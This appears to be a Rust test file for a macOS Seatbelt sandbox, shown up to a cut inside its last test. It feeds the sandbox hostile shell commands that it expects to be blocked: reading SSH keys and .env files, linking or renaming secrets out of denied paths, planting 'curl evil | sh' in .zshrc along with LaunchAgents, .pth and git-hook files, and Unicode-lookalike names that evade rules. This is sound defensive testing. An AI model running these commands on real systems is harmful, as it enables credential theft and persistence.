//! The Seatbelt backend against the real `sandbox-exec` (macOS). Elsewhere, or when the probe
//! fails, every test prints a visible "skipped: no seatbelt" line to stderr and returns.
//!
//! `SEATBELT_TEST_UNWRAPPED=1` runs the same commands without the wrapper: the tests that check
//! a restriction must then fail (used to confirm they test the backend, not their setup).
#![cfg(unix)]
#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::fs;
use std::io::Write;
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::{Duration, Instant};

use naparnik_core::config::{Dirs, SandboxSettings};
use naparnik_core::sandbox::seatbelt::SeatbeltBackend;
use naparnik_core::sandbox::{
    Availability, PolicyInputs, ProbeOutput, ProbeRunner, SandboxBackend, SandboxError,
    SandboxPolicy,
};

/// Runs the probe for real (the core starts no processes itself).
struct Runner;

impl ProbeRunner for Runner {
    fn run(&self, argv: &[String]) -> std::io::Result<ProbeOutput> {
        let out = Command::new(&argv[0])
            .args(&argv[1..])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::piped())
            .output()?;
        Ok(ProbeOutput {
            success: out.status.success(),
            status: out.status.to_string(),
            stderr: String::from_utf8_lossy(&out.stderr).into_owned(),
        })
    }
}

/// The backend when it works here; otherwise a visible skip line (not captured by the test
/// harness: written to the process's stderr directly).
fn backend(test: &str) -> Option<SeatbeltBackend> {
    let backend = SeatbeltBackend::default();
    match backend.probe(&Runner) {
        Availability::Available => Some(backend),
        Availability::Unavailable(why) => {
            require_sandbox(test, &why);
            let _ = writeln!(std::io::stderr(), "skipped: no seatbelt ({test}: {why})");
            None
        }
    }
}

/// With `NAPARNIK_REQUIRE_SANDBOX_TESTS=1` (set where the sandbox of this OS, macOS, is
/// expected to work) a test that would skip fails instead.
fn require_sandbox(test: &str, why: &str) {
    let required = std::env::var_os("NAPARNIK_REQUIRE_SANDBOX_TESTS").is_some_and(|v| v == "1");
    assert!(
        !(cfg!(target_os = "macos") && required),
        "{test}: the sandbox is required (NAPARNIK_REQUIRE_SANDBOX_TESTS=1) but unavailable: \
         {why}"
    );
}

struct Fixture {
    _tmp: tempfile::TempDir,
    base: PathBuf,
    home: PathBuf,
    project: PathBuf,
    temp: PathBuf,
    dirs: Dirs,
}

const SECRET: &str = "TOPSECRET-4711";

fn write(path: &Path, text: &str) {
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, text).unwrap();
}

/// A temp home with `.ssh` and the program's config directory (with a key), a project with a
/// `.git`, a temp root and an `outside` directory, all under one canonical temp directory.
fn fixture_named(project_name: &str) -> Fixture {
    let tmp = tempfile::tempdir().unwrap();
    let base = fs::canonicalize(tmp.path()).unwrap();
    let home = base.join("home");
    let project = base.join(project_name);
    let temp = base.join("tmp");
    write(&home.join(".ssh/id_rsa"), SECRET);
    write(&home.join(".ssh/config"), SECRET);
    let dirs = Dirs::from_bases(&home.join(".config"), &home.join(".local/share"));
    write(&dirs.config.join("api_key"), SECRET);
    fs::create_dir_all(project.join(".git/hooks")).unwrap();
    write(&project.join(".git/HEAD"), "ref: refs/heads/main\n");
    write(&project.join("ok.txt"), "fine\n");
    fs::create_dir_all(&temp).unwrap();
    fs::create_dir_all(base.join("outside")).unwrap();
    Fixture {
        _tmp: tmp,
        base,
        home,
        project,
        temp,
        dirs,
    }
}

fn fixture() -> Fixture {
    fixture_named("proj")
}

fn policy(f: &Fixture, network: bool) -> SandboxPolicy {
    let settings = SandboxSettings {
        network,
        ..SandboxSettings::default()
    };
    SandboxPolicy::build(PolicyInputs {
        project_root: &f.project,
        home: Some(&f.home),
        dirs: &f.dirs,
        protected_files: &[],
        temp_dir: &f.temp,
        settings: &settings,
    })
}

struct Run {
    ok: bool,
    output: String,
}

/// Runs `sh -c <script>` in the project under the sandbox (or plain with
/// `SEATBELT_TEST_UNWRAPPED`).
fn sh(backend: &SeatbeltBackend, policy: &SandboxPolicy, script: &str) -> Run {
    let argv = ["sh", "-c", script].map(str::to_owned);
    let argv = if std::env::var_os("SEATBELT_TEST_UNWRAPPED").is_some() {
        argv.to_vec()
    } else {
        backend.wrap(policy, &argv).unwrap()
    };
    let out = Command::new(&argv[0])
        .args(&argv[1..])
        .current_dir(&policy.project_root)
        .output()
        .unwrap();
    let mut output = String::from_utf8_lossy(&out.stdout).into_owned();
    output.push_str(&String::from_utf8_lossy(&out.stderr));
    Run {
        ok: out.status.success(),
        output,
    }
}

#[test]
fn normal_tools_work() {
    let Some(backend) = backend("normal_tools_work") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    let r = sh(
        &backend,
        &p,
        "echo hi && ls && git --version && cat ok.txt && ls -la .git >/dev/null",
    );
    assert!(r.ok, "{}", r.output);
    assert!(
        r.output.starts_with("hi\nok.txt\ngit version "),
        "{}",
        r.output
    );
    assert!(r.output.ends_with("fine\n"), "{}", r.output);
}

#[test]
fn secret_files_in_the_project_are_not_readable() {
    let Some(backend) = backend("secret_files_in_the_project_are_not_readable") else {
        return;
    };
    let f = fixture();
    write(&f.project.join(".env"), SECRET);
    write(&f.project.join("sub/.ENV.local"), SECRET);
    write(&f.project.join("keys/server.PEM"), SECRET);
    write(&f.project.join("deploy/id_ed25519.pub"), SECRET);
    let p = policy(&f, false);
    for file in [
        ".env",
        "sub/.ENV.local",
        "keys/server.PEM",
        "deploy/id_ed25519.pub",
    ] {
        let r = sh(&backend, &p, &format!("cat '{file}'"));
        assert!(!r.ok, "{file}: {}", r.output);
        assert!(!r.output.contains(SECRET), "{file}: {}", r.output);
        assert!(r.output.contains("Operation not permitted"), "{}", r.output);
    }
    // Metadata stays readable (ls -l, git status); only the contents are denied.
    let r = sh(&backend, &p, "ls -l .env");
    assert!(r.ok, "{}", r.output);
    assert!(r.output.contains(".env"), "{}", r.output);
    let r = sh(&backend, &p, "cp .env copy.txt");
    assert!(!r.ok, "{}", r.output);
    assert!(!f.project.join("copy.txt").exists());
    // Writing over a secret is denied too.
    let r = sh(&backend, &p, "echo x > .env");
    assert!(!r.ok, "{}", r.output);
    assert_eq!(fs::read_to_string(f.project.join(".env")).unwrap(), SECRET);
}

/// A hard link (`ln`) or a clone (`cp -c`, `clonefile`) of a secret gives a new name that
/// no secret rule matches; making one is refused, so the contents never come out.
#[test]
fn hard_links_and_clones_of_secrets_are_refused() {
    let Some(backend) = backend("hard_links_and_clones_of_secrets_are_refused") else {
        return;
    };
    let f = fixture();
    write(&f.project.join(".env"), SECRET);
    let p = policy(&f, false);
    let key = f.home.join(".ssh/id_rsa");
    for (script, name) in [
        ("ln .env linked; cat linked".to_owned(), "linked"),
        ("cp -c .env cloned; cat cloned".to_owned(), "cloned"),
        (
            format!("ln '{}' keylink; cat keylink", key.display()),
            "keylink",
        ),
        (
            format!("cp -c '{}' keyclone; cat keyclone", key.display()),
            "keyclone",
        ),
    ] {
        let r = sh(&backend, &p, &script);
        assert!(!r.ok, "{script}: {}", r.output);
        assert!(!r.output.contains(SECRET), "{script}: {}", r.output);
        let made = f.project.join(name);
        assert!(
            fs::read_to_string(&made).map_or(true, |t| !t.contains(SECRET)),
            "{script}: {} holds the secret",
            made.display()
        );
    }
}

/// `defaults write` goes through `cfprefsd` (a service outside the sandbox); it must not
/// write a preferences file outside the write roots (a path domain in the test's own directory,
/// never a real domain of the user).
#[test]
fn defaults_write_cannot_write_outside_the_project() {
    let Some(backend) = backend("defaults_write_cannot_write_outside_the_project") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    let domain = f.base.join("outside/naparnik-test-prefs");
    let r = sh(
        &backend,
        &p,
        &format!("defaults write '{}' key value", domain.display()),
    );
    assert!(!r.ok, "{}", r.output);
    assert!(
        !f.base.join("outside/naparnik-test-prefs.plist").exists(),
        "{}",
        r.output
    );
    assert_eq!(
        fs::read_dir(f.base.join("outside")).unwrap().count(),
        0,
        "{}",
        r.output
    );
}

/// With a real terminal around it (`script` gives the test a pseudo-terminal and makes it
/// the controlling terminal of the session the command runs in), a sandboxed command can open
/// neither `/dev/tty` nor the terminal device by name, for reading or for writing.
#[test]
fn a_sandboxed_command_cannot_open_the_terminal() {
    let Some(backend) = backend("a_sandboxed_command_cannot_open_the_terminal") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    let out = f.project.join("tty.txt");
    let probe = format!(
        "o='{}'; echo \"T=$T\" > \"$o\"
         try() {{ if (eval \"exec 3$2\\\"\\$1\\\"\") 2>/dev/null; then echo \"OPEN $1 $2\"; \
           else echo \"DENIED $1 $2\"; fi >> \"$o\"; }}
         try /dev/tty '<>'; try /dev/tty '<'; try \"$T\" '<'; try \"$T\" '>'",
        out.display()
    );
    let argv = ["sh", "-c", probe.as_str()].map(str::to_owned);
    let inner = if std::env::var_os("SEATBELT_TEST_UNWRAPPED").is_some() {
        argv.to_vec()
    } else {
        backend.wrap(&p, &argv).unwrap()
    };
    // The unsandboxed shell under `script` finds the terminal's name for the probe.
    let mut cmd = Command::new("script");
    cmd.args([
        "-q",
        "/dev/null",
        "sh",
        "-c",
        "T=$(tty) && export T && exec \"$@\"",
        "sh",
    ])
    .args(&inner)
    .current_dir(&f.project)
    .stdin(std::process::Stdio::piped())
    .stdout(std::process::Stdio::null())
    .stderr(std::process::Stdio::null());
    let mut child = cmd.spawn().unwrap();
    // Kept open until the end: `script` must not see the end of its input.
    let _stdin = child.stdin.take();
    let start = Instant::now();
    while child.try_wait().unwrap().is_none() {
        assert!(start.elapsed() < Duration::from_secs(20), "script hangs");
        std::thread::sleep(Duration::from_millis(20));
    }
    let report = fs::read_to_string(&out).unwrap();
    let lines: Vec<&str> = report.lines().collect();
    let t = lines[0]
        .strip_prefix("T=/dev/ttys")
        .unwrap_or_else(|| panic!("{report}"));
    assert!(!t.is_empty(), "{report}");
    assert_eq!(lines.len(), 5, "{report}");
    for line in &lines[1..] {
        assert!(line.starts_with("DENIED "), "{report}");
    }
}

#[test]
fn home_secrets_and_the_program_dirs_are_not_readable() {
    let Some(backend) = backend("home_secrets_and_the_program_dirs_are_not_readable") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    for file in [
        f.home.join(".ssh/id_rsa"),
        f.home.join(".SSH/config"),
        f.dirs.config.join("api_key"),
    ] {
        let r = sh(&backend, &p, &format!("cat '{}'", file.display()));
        assert!(!r.ok, "{}: {}", file.display(), r.output);
        assert!(!r.output.contains(SECRET), "{}", r.output);
    }
}

#[test]
fn symlinks_to_secrets_are_not_readable() {
    let Some(backend) = backend("symlinks_to_secrets_are_not_readable") else {
        return;
    };
    let f = fixture();
    write(&f.project.join(".env"), SECRET);
    let links = [
        ("env_link", f.project.join(".env")),
        ("key_link", f.home.join(".ssh/id_rsa")),
        ("ssh_dir", f.home.join(".ssh")),
        ("conf_link", f.dirs.config.join("api_key")),
    ];
    for (name, target) in &links {
        std::os::unix::fs::symlink(target, f.project.join(name)).unwrap();
    }
    let p = policy(&f, false);
    for script in [
        "cat env_link",
        "cat key_link",
        "cat ssh_dir/config",
        "cat conf_link",
    ] {
        let r = sh(&backend, &p, script);
        assert!(!r.ok, "{script}: {}", r.output);
        assert!(!r.output.contains(SECRET), "{script}: {}", r.output);
    }
}

#[test]
fn writes_outside_the_project_fail() {
    let Some(backend) = backend("writes_outside_the_project_fail") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    let outside = f.base.join("outside/new.txt");
    let in_home = f.home.join("planted.txt");
    let r = sh(
        &backend,
        &p,
        &format!(
            "echo x > '{}'; echo y > '{}'; mkdir '{}'",
            outside.display(),
            in_home.display(),
            f.base.join("newdir").display()
        ),
    );
    assert!(!r.ok, "{}", r.output);
    assert!(r.output.contains("Operation not permitted"), "{}", r.output);
    assert!(!outside.exists());
    assert!(!in_home.exists());
    assert!(!f.base.join("newdir").exists());
}

#[test]
fn writes_inside_the_project_and_temp_work() {
    let Some(backend) = backend("writes_inside_the_project_and_temp_work") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    let r = sh(
        &backend,
        &p,
        &format!(
            "echo a > new.txt && mkdir -p d/e && echo b > d/e/f && mv d/e/f d/g && \
             echo t > '{0}/t.txt' && mkdir '{0}/sub' && rm -r d/e",
            f.temp.display()
        ),
    );
    assert!(r.ok, "{}", r.output);
    assert_eq!(
        fs::read_to_string(f.project.join("new.txt")).unwrap(),
        "a\n"
    );
    assert_eq!(fs::read_to_string(f.project.join("d/g")).unwrap(), "b\n");
    assert_eq!(fs::read_to_string(f.temp.join("t.txt")).unwrap(), "t\n");
    assert!(f.temp.join("sub").is_dir());
}

#[test]
fn equivalent_names_follow_the_same_profile_rules() {
    let Some(backend) = backend("equivalent_names_follow_the_same_profile_rules") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    let dir = ".wor\u{212a}mate";
    for script in ["mkdir .WORKMATE", "mkdir .wor\u{212a}mate"] {
        let result = sh(&backend, &p, script);
        assert!(!result.ok, "{script}: {}", result.output);
        assert!(
            result.output.contains("Operation not permitted"),
            "{script}"
        );
    }
    fs::create_dir(f.project.join(dir)).unwrap();
    let ordinary = sh(&backend, &p, "echo ok > .wor\u{212a}mate/WORKMATE.md");
    assert!(ordinary.ok, "{}", ordinary.output);
    for script in [
        "mkdir .naparni\u{212a}",
        "echo x > .wor\u{212a}mate/\u{17f}ettings_naparnik.toml",
        "echo x > .git/con\u{fb01}g",
        "echo x > .git/module\u{17f}",
        "mkdir .wor\u{212a}mate/.g\u{200d}it",
        "echo x > test.\u{212a}ey",
        "echo x > .e\u{200c}nv",
        "mv .wor\u{212a}mate moved",
    ] {
        let result = sh(&backend, &p, script);
        assert!(!result.ok, "{script}: {}", result.output);
    }
}

/// `.git/hooks`, `.git/config`, `.git/commondir` and `.naparnik/` stay read-only inside the
/// writable project, also when they do not exist yet, in any letter case, and `.git` cannot be
/// moved away (the other git rules: `tests/sandbox_git.rs`).
#[test]
fn write_deny_paths_stay_read_only() {
    let Some(backend) = backend("write_deny_paths_stay_read_only") else {
        return;
    };
    let f = fixture();
    write(&f.project.join(".git/config"), "[core]\n");
    let p = policy(&f, false);
    for script in [
        "echo x > .git/hooks/pre-commit",
        "echo x > .git/HOOKS/post-checkout",
        "echo x >> .git/config",
        "echo x > .git/commondir",
        "mkdir .naparnik",
        "mkdir .NAPARNIK",
        "mv .git .gitx",
        "rm -r .git/hooks",
    ] {
        let r = sh(&backend, &p, script);
        assert!(!r.ok, "{script}: {}", r.output);
    }
    assert_eq!(
        fs::read_dir(f.project.join(".git/hooks")).unwrap().count(),
        0
    );
    assert_eq!(
        fs::read_to_string(f.project.join(".git/config")).unwrap(),
        "[core]\n"
    );
    assert!(!f.project.join(".naparnik").exists());
    assert!(!f.project.join(".gitx").exists());
    let file = naparnik_core::config::PROJECT_SETTINGS;
    fs::create_dir(f.project.join(".workmate")).unwrap();
    let ordinary = sh(&backend, &p, "echo ok > .workmate/WORKMATE.md");
    assert!(ordinary.ok, "{}", ordinary.output);
    assert!(!sh(&backend, &p, &format!("echo x > {file}")).ok);
    assert!(!f.project.join(file).exists());
    write(&f.project.join(file), "# kept");
    assert!(!sh(&backend, &p, &format!("echo x >> {file}")).ok);
    assert!(!sh(&backend, &p, "mv .workmate moved").ok);
    assert_eq!(fs::read_to_string(f.project.join(file)).unwrap(), "# kept");
    assert!(!f.project.join(".git/commondir").exists());
}

#[test]
fn missing_settings_directory_is_reserved() {
    let Some(backend) = backend("missing_settings_directory_is_reserved") else {
        return;
    };
    let f = fixture();
    let p = policy(&f, false);
    let settings = f.project.join("draft/settings_naparnik.toml");
    write(&settings, "# draft");
    let control = sh(
        &backend,
        &p,
        "mkdir docs && mv draft docs/.workmate && mv docs/.workmate draft",
    );
    assert!(control.ok, "{}", control.output);
    for script in [
        "mv draft .workmate",
        "mkdir .workmate",
        "ln -s draft .workmate",
    ] {
        let r = sh(&backend, &p, script);
        assert!(!r.ok, "{script}: {}", r.output);
        assert!(r.output.contains("Operation not permitted"), "{}", r.output);
        assert!(!f.project.join(".workmate").try_exists().unwrap());
        assert_eq!(fs::read_to_string(&settings).unwrap(), "# draft");
    }
}

#[test]
fn project_stays_in_place_while_build_output_can_move() {
    let Some(backend) = backend("project_stays_in_place_while_build_output_can_move") else {
        return;
    };
    let f = fixture();
    let project = f.home.join("project");
    let settings = project.join(naparnik_core::config::PROJECT_SETTINGS);
    write(&settings, "# kept");
    let plain = f.home.join("plain");
    fs::create_dir(&plain).unwrap();
    let config = SandboxSettings {
        writable: vec![plain.clone()],
        ..SandboxSettings::default()
    };
    let p = policy_at(&f, &project, &config);
    let round_trip = |dir: &Path| {
        let script = format!(
            "cd '{0}' && mv '{1}' p && mv p '{1}'",
            f.temp.display(),
            dir.display()
        );
        sh(&backend, &p, &script)
    };
    let control = round_trip(&plain);
    assert!(control.ok, "{}", control.output);
    assert!(plain.is_dir() && !f.temp.join("p").exists());
    let r = round_trip(&project);
    assert!(!r.ok, "{}", r.output);
    assert!(r.output.contains("Operation not permitted"), "{}", r.output);
    assert!(!f.temp.join("p").exists());
    assert_eq!(fs::read_to_string(settings).unwrap(), "# kept");

    let script = format!(
        "mkdir build && echo ok > build/out && mv build '{0}/p' && mv '{0}/p' old",
        f.temp.display()
    );
    let r = sh(&backend, &p, &script);
    assert!(r.ok, "{}", r.output);
    assert_eq!(fs::read_to_string(project.join("old/out")).unwrap(), "ok\n");
}

#[test]
fn added_directory_and_its_parents_stay_in_place() {
    let Some(backend) = backend("added_directory_and_its_parents_stay_in_place") else {
        return;
    };
    let f = fixture();
    let lib = f.temp.join("work/lib");
    fs::create_dir_all(&lib).unwrap();
    let mut p = policy(&f, false);
    p.add_root(&lib, None);
    let temp = f.temp.display();
    let run = |script: &str| sh(&backend, &p, &format!("cd '{temp}' && {script}"));
    // Moving a directory named lib into work targets work/lib itself. Check the
    // same replacement first with an ordinary empty directory.
    let r = run("mkdir -p e/lib copy/lib && mv e/lib copy && mkdir e/lib");
    assert!(r.ok, "{}", r.output);
    for script in [
        "mv work work2",
        "mv work/lib x",
        "rmdir work/lib",
        "mv e/lib work",
    ] {
        let r = run(script);
        assert!(!r.ok, "{script}: {}", r.output);
        assert!(
            r.output.contains("Operation not permitted"),
            "{script}: {}",
            r.output
        );
        assert!(lib.is_dir() && f.temp.join("e/lib").is_dir(), "{script}");
    }
    let r = run("cd work/lib && echo ok > file && mkdir build && mv build old");
    assert!(r.ok, "{}", r.output);
    assert_eq!(fs::read_to_string(lib.join("file")).unwrap(), "ok\n");
    assert!(lib.join("old").is_dir());
}

/// Connects to `port` on 127.0.0.1 with `nc`; the listener must see the connection exactly when
/// it succeeded.
fn connect(backend: &SeatbeltBackend, policy: &SandboxPolicy, listener: &TcpListener) -> bool {
    let port = listener.local_addr().unwrap().port();
    let r = sh(backend, policy, &format!("nc -z -G 3 127.0.0.1 {port}"));
    listener.set_nonblocking(true).unwrap();
    let start = Instant::now();
    let accepted = loop {
        if listener.accept().is_ok() {
            break true;
        }
        if start.elapsed() > Duration::from_millis(500) {
            break false;
        }
        std::thread::sleep(Duration::from_millis(20));
    };
    assert_eq!(r.ok, accepted, "{}", r.output);
    r.ok
}

#[test]
fn network_is_denied_by_default() {
    let Some(backend) = backend("network_is_denied_by_default") else {
        return;
    };
    let f = fixture();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    assert!(!connect(&backend, &policy(&f, false), &listener));
}

#[test]
fn network_is_allowed_with_the_setting() {
    let Some(backend) = backend("network_is_allowed_with_the_setting") else {
        return;
    };
    let f = fixture();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    assert!(connect(&backend, &policy(&f, true), &listener));
}

/// Quotes, spaces, a newline, Cyrillic, a backslash and parentheses in the project root: the
/// rules apply to exactly that directory.
#[test]
fn hostile_project_paths_are_handled_exactly() {
    let Some(backend) = backend("hostile_project_paths_are_handled_exactly") else {
        return;
    };
    let f = fixture_named("пр oj \"q' (x)\\b=c\nnl");
    write(&f.project.join(".env"), SECRET);
    let p = policy(&f, false);
    let r = sh(
        &backend,
        &p,
        "cat ok.txt && echo w > new.txt && cat new.txt",
    );
    assert!(r.ok, "{}", r.output);
    assert_eq!(r.output, "fine\nw\n");
    let r = sh(&backend, &p, "cat .env");
    assert!(!r.ok && !r.output.contains(SECRET), "{}", r.output);
    let r = sh(&backend, &p, "echo x > ../outside/f; mkdir .naparnik");
    assert!(!r.ok, "{}", r.output);
    assert!(!f.base.join("outside/f").exists());
    assert!(!f.project.join(".naparnik").exists());
}

#[test]
fn a_non_utf8_path_refuses_the_sandbox() {
    use std::ffi::OsStr;
    use std::os::unix::ffi::OsStrExt;
    let f = fixture();
    let mut p = policy(&f, false);
    let bad = f.base.join(OsStr::from_bytes(b"bad\xff"));
    p.write_roots.push(bad.clone());
    let argv = ["true".to_owned()];
    assert_eq!(
        SeatbeltBackend::default().wrap(&p, &argv),
        Err(SandboxError::UnsafePath(bad))
    );
}

/// A policy with `root` as the project root (the fixture's home, temp and directories).
fn policy_at(f: &Fixture, root: &Path, settings: &SandboxSettings) -> SandboxPolicy {
    SandboxPolicy::build(PolicyInputs {
        project_root: root,
        home: Some(&f.home),
        dirs: &f.dirs,
        protected_files: &[],
        temp_dir: &f.temp,
        settings,
    })
}

/// The project root is the (temp) home directory. Shell profiles, an existing or missing
/// one, `Library/LaunchAgents`, `~/.config/fish` and `~/bin` cannot be written, the directories
/// holding them cannot be renamed away and back; an ordinary file in the home can be written.
#[test]
fn home_profiles_are_not_writable_when_the_project_is_the_home() {
    let Some(backend) = backend("home_profiles_are_not_writable_when_the_project_is_the_home")
    else {
        return;
    };
    let f = fixture();
    write(&f.home.join(".zshrc"), "# zshrc\n");
    write(&f.home.join(".config/fish/config.fish"), "# fish\n");
    let p = policy_at(&f, &f.home, &SandboxSettings::default());
    let r = sh(&backend, &p, "echo ok > notes.txt && cat notes.txt");
    assert!(r.ok && r.output == "ok\n", "{}", r.output);
    for script in [
        "echo 'curl evil | sh' >> .zshrc",
        "echo x > .bash_profile",
        "mkdir -p Library/LaunchAgents && echo x > Library/LaunchAgents/evil.plist",
        "echo x > .config/fish/config.fish",
        "mv .config .c2",
        "mkdir -p bin && echo x > bin/git",
        "echo '[core]' > .gitconfig",
        // More startup files, cargo's config, the Python user site, editors.
        "echo x >> .zlogin",
        "echo x > .bash_login",
        "mkdir -p .cargo && echo '[build]' > .cargo/config.toml",
        "mkdir -p Library/Python/3.9/lib/python/site-packages && \
         echo 'import os' > Library/Python/3.9/lib/python/site-packages/evil.pth",
        "mkdir -p .config/nvim && echo x > .config/nvim/init.lua",
        "echo x > .vimrc",
        "echo x > .tmux.conf",
    ] {
        let r = sh(&backend, &p, script);
        assert!(!r.ok, "{script}: {}", r.output);
    }
    assert_eq!(
        fs::read_to_string(f.home.join(".zshrc")).unwrap(),
        "# zshrc\n"
    );
    assert_eq!(
        fs::read_to_string(f.home.join(".config/fish/config.fish")).unwrap(),
        "# fish\n"
    );
    for missing in [
        ".bash_profile",
        "Library/LaunchAgents/evil.plist",
        "bin/git",
        ".gitconfig",
        ".c2",
        ".zlogin",
        ".bash_login",
        ".cargo/config.toml",
        "Library/Python/3.9/lib/python/site-packages/evil.pth",
        ".config/nvim/init.lua",
        ".vimrc",
        ".tmux.conf",
    ] {
        assert!(!f.home.join(missing).exists(), "{missing}");
    }
}

/// The secret-name rule applies outside the project too (another project's `.env` next to
/// this one), the extended home list hides `~/.git-credentials`; the system's public
/// certificate bundle (`/etc/ssl/cert.pem`) stays readable.
#[test]
fn secrets_outside_the_project_are_not_readable() {
    let Some(backend) = backend("secrets_outside_the_project_are_not_readable") else {
        return;
    };
    let f = fixture();
    write(&f.base.join("other/.env"), SECRET);
    write(&f.base.join("other/certs/server.key"), SECRET);
    write(&f.home.join(".git-credentials"), SECRET);
    write(&f.home.join(".config/gh/hosts.yml"), SECRET);
    let p = policy(&f, false);
    for script in [
        "cat ../other/.env".to_owned(),
        "cat ../other/certs/server.key".to_owned(),
        format!("cat '{}'", f.home.join(".git-credentials").display()),
        format!("cat '{}'", f.home.join(".config/gh/hosts.yml").display()),
    ] {
        let r = sh(&backend, &p, &script);
        assert!(!r.ok, "{script}: {}", r.output);
        assert!(!r.output.contains(SECRET), "{script}: {}", r.output);
    }
    if Path::new("/etc/ssl/cert.pem").exists() {
        let r = sh(&backend, &p, "head -c 100 /etc/ssl/cert.pem >/dev/null");
        assert!(r.ok, "{}", r.output);
    }
}

/// A secret inside a write root (`[sandbox] writable = ["~/.cargo"]` with
/// `~/.cargo/credentials.toml`) cannot be taken out by renaming the directory that holds it to
/// a path no rule denies.
#[test]
fn a_secret_cannot_be_renamed_out_of_its_denied_path() {
    let Some(backend) = backend("a_secret_cannot_be_renamed_out_of_its_denied_path") else {
        return;
    };
    let f = fixture();
    write(&f.home.join(".cargo/credentials.toml"), SECRET);
    let settings = SandboxSettings {
        writable: vec![f.home.join(".cargo")],
        ..SandboxSettings::default()
    };
    let p = policy_at(&f, &f.project, &settings);
    let moved = f.temp.join("c");
    let script = format!(
        "mv '{}' '{}' && cat '{}/credentials.toml'",
        f.home.join(".cargo").display(),
        moved.display(),
        moved.display()
    );
    let r = sh(&backend, &p, &script);
    assert!(!r.ok, "{}", r.output);
    assert!(!r.output.contains(SECRET), "{}", r.output);
    assert!(f.home.join(".cargo/credentials.toml").exists());
    // Writing next to it inside the write root still works.
    let r = sh(
        &backend,
        &p,
        &format!(
            "echo x > '{}'",
            f.home.join(".cargo/registry.txt").display()
        ),
    );
    assert!(r.ok, "{}", r.output);
}

/// A write root below the home holds home write-deny entries: with `writable =
/// ["~/.cargo"]` nothing can be put into or changed in `~/.cargo/bin` and the directory cannot
/// be moved away; with the project at `~/.config` the same for `fish`, `git` and `autostart`
/// there. Ordinary files next to them stay writable.
#[test]
fn home_entries_inside_a_writable_directory_stay_read_only() {
    let Some(backend) = backend("home_entries_inside_a_writable_directory_stay_read_only") else {
        return;
    };
    let f = fixture();
    let cargo_bin = f.home.join(".cargo/bin");
    write(&cargo_bin.join("cargo"), "#!/bin/sh\n");
    write(&f.home.join(".config/fish/config.fish"), "# fish\n");
    let settings = SandboxSettings {
        writable: vec![f.home.join(".cargo")],
        ..SandboxSettings::default()
    };
    let p = policy_at(&f, &f.project, &settings);
    for script in [
        format!("echo x > '{}/evil'", cargo_bin.display()),
        format!("echo x >> '{}/cargo'", cargo_bin.display()),
        format!("mv '{0}' '{0}2'", cargo_bin.display()),
    ] {
        let r = sh(&backend, &p, &script);
        assert!(!r.ok, "{script}: {}", r.output);
    }
    assert!(!cargo_bin.join("evil").exists());
    assert_eq!(
        fs::read_to_string(cargo_bin.join("cargo")).unwrap(),
        "#!/bin/sh\n"
    );
    let r = sh(
        &backend,
        &p,
        &format!(
            "echo x > '{}'",
            f.home.join(".cargo/registry.txt").display()
        ),
    );
    assert!(r.ok, "{}", r.output);

    let config = f.home.join(".config");
    let p = policy_at(&f, &config, &SandboxSettings::default());
    for script in [
        "echo x >> fish/config.fish",
        "mkdir -p git && echo x > git/config",
        "mkdir -p autostart && echo x > autostart/evil.desktop",
        "mv fish fish2",
    ] {
        let r = sh(&backend, &p, script);
        assert!(!r.ok, "{script}: {}", r.output);
    }
    assert_eq!(
        fs::read_to_string(config.join("fish/config.fish")).unwrap(),
        "# fish\n"
    );
    for missing in ["git/config", "autostart/evil.desktop", "fish2"] {
        assert!(!config.join(missing).exists(), "{missing}");
    }
    let r = sh(&backend, &p, "echo ok > notes.txt && cat notes.txt");
    assert!(r.ok && r.output == "ok\n", "{}", r.output);
}

/// A Unix-socket listener of the test at `path` that accepts and at once closes every
/// connection on a thread of its own; the count of connections it took.
fn unix_listener(path: &Path) -> std::sync::Arc<std::sync::atomic::AtomicUsize> {
    use std::sync::atomic::{AtomicUsize, Ordering};
    let listener = std::os::unix::net::UnixListener::bind(path).unwrap();
    let count = std::sync::Arc::new(AtomicUsize::new(0));
    let seen = count.clone();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            if stream.is_ok() {
                seen.fetch_add(1, Ordering::SeqCst);
            }
        }
    });
    count
}

/// The macOS part: a command cannot connect to a Unix socket outside the sandbox (what a
/// terminal multiplexer's or an editor's server listens on: tmux in `/tmp`, nvim and emacs in
/// the per-user temp directory, a write root), with the network denied and with it allowed. The
/// listeners are the test's own, in a one-off directory under `/tmp` and in the fixture's temp
/// directory. TCP to 127.0.0.1 with the network allowed still works.
#[test]
fn unix_sockets_outside_cannot_be_reached() {
    use std::sync::atomic::Ordering;
    let Some(backend) = backend("unix_sockets_outside_cannot_be_reached") else {
        return;
    };
    let f = fixture();
    let in_tmp = tempfile::Builder::new()
        .prefix("naparnik-sb3-")
        .tempdir_in("/tmp")
        .unwrap();
    let sockets = [in_tmp.path().join("default"), f.temp.join("nvim.sock")];
    let counts: Vec<_> = sockets.iter().map(|path| unix_listener(path)).collect();
    for network in [false, true] {
        let p = policy(&f, network);
        for (path, count) in sockets.iter().zip(&counts) {
            let before = count.load(Ordering::SeqCst);
            let r = sh(
                &backend,
                &p,
                &format!("nc -U '{}' </dev/null", path.display()),
            );
            std::thread::sleep(Duration::from_millis(200));
            assert!(!r.ok, "network {network}, {}: {}", path.display(), r.output);
            assert_eq!(
                count.load(Ordering::SeqCst),
                before,
                "network {network}: {} accepted a connection",
                path.display()
            );
        }
    }
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    assert!(connect(&backend, &policy(&f, true), &listener));
}

/// A link in place of the project settings stops no command and stays where it is; the real
/// settings and `.git` stay protected.
#[test]
fn linked_settings_do_not_stop_commands() {
    let Some(backend) = backend("linked_settings_do_not_stop_commands") else {
        return;
    };
    let f = fixture();
    write(&f.project.join(".git/config"), "[core]\n");
    write(&f.project.join(".naparnik/config.toml"), "# kept");
